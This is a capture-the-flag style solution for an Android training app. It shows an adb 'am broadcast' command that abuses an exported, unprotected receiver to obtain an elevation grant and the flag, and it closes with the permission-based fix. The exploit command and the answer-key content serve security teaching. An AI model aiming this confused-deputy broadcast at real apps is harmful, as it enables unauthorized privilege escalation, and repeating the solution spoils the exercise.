**Full solution.** The exported, unguarded `GrantReceiver` mints an elevation grant for any caller (confused deputy) and hands it back via `setResultData`. `am broadcast` sends an ordered broadcast and prints the result:

```bash
adb shell am broadcast -a org.masdojo.vaultbank.action.ELEVATE \
  --es requester attacker -n org.masdojo.vaultbank/.GrantReceiver
# Broadcast completed: result=0, data="FLAG{c0nfus3d_d3puty_...}"
```

The receiver also logs it (`adb logcat -d -s VaultBank` → `MASDOJO_UNLOCK:`). Submit the
`FLAG{c0nfus3d_d3puty_...}`; it is seeded per learner. The fix: guard the receiver with a
signature-level permission and verify the caller - or don't export a
privilege-granting action at all.
